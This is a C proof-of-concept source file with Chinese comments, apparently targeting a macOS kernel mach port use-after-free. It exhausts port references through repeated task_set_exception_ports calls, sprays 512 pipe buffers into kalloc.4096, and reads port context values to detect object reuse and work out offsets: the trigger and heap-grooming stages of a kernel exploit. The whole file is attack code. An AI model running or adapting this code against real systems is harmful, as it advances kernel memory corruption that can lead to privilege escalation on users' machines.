// nostalgic / RW-macOS：mach port UAF 验证 + 堆喷定位
// clang -o poc poc.c -framework IOKit -framework Foundation
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <mach/mach.h>
#include <mach/thread_status.h>
#include <pthread.h>
#include <unistd.h>

#define NFDS 512

static mach_port_t make_port(void) {
    mach_port_t p = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p);
    if (kr != KERN_SUCCESS) { printf("[-] allocate: %s\n", mach_error_string(kr)); return MACH_PORT_NULL; }
    kr = mach_port_insert_right(mach_task_self(), p, p, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) { printf("[-] insert_right: %s\n", mach_error_string(kr)); return MACH_PORT_NULL; }
    return p;
}

static boolean_t port_alive(mach_port_t p) {
    mach_port_type_t type = 0;
    kern_return_t kr = mach_port_type(mach_task_self(), p, &type);
    return (kr == KERN_SUCCESS) && (type & MACH_PORT_TYPE_SEND);
}

// 反复调用 task_set_exception_ports，消耗 reference
static void exhaust_refs(mach_port_t p, int times) {
    for (int i = 0; i < times; i++) {
        kern_return_t kr = task_set_exception_ports(mach_task_self(),
                                                    EXC_MASK_BAD_ACCESS,
                                                    p,
                                                    EXCEPTION_DEFAULT,
                                                    THREAD_STATE_NONE);
        printf("[*] round %d kr=%d alive=%d\n", i, kr, port_alive(p));
        if (!port_alive(p)) { printf("[+] port died after %d calls (UAF window)\n", i + 1); break; }
    }
}

int main(void) {
    printf("[*] nostalgic PoC\n");

    // 1) 造一个 port，打标记
    mach_port_t victim = make_port();
    if (victim == MACH_PORT_NULL) return 1;
    printf("[*] victim port = 0x%x\n", victim);

    mach_port_set_context(mach_task_self(), victim, 0x133700000000ULL | 1);
    uint64_t ctx = 0;
    mach_port_get_context(mach_task_self(), victim, &ctx);
    printf("[*] context = 0x%llx\n", (unsigned long long)ctx);

    // 2) 消耗 reference
    exhaust_refs(victim, 8);

    // 3) pipe 侧 kalloc.4096 喷射 + 标记扫描
    int fds[NFDS][2];
    for (int i = 0; i < NFDS; i++) {
        if (pipe(fds[i]) != 0) { perror("pipe"); return 1; }
        char *buf = (char *)malloc(0x1000);
        memset(buf, 0x41, 0x1000);
        write(fds[i][1], buf, 0x1000);   // kalloc.4096
        free(buf);
    }
    printf("[*] sprayed %d pipes with kalloc.4096\n", NFDS);

    // 4) 若 victim 被复用，mach_port_set_context 会写到新对象上；
    //    再用 get_context 观察值变化，反推 victim 与 pipe buffer 的 offset。
    mach_port_set_context(mach_task_self(), victim, 0x41414141);
    mach_port_get_context(mach_task_self(), victim, &ctx);
    printf("[*] after spray, context = 0x%llx\n", (unsigned long long)ctx);

    sleep(1);
    return 0;
}
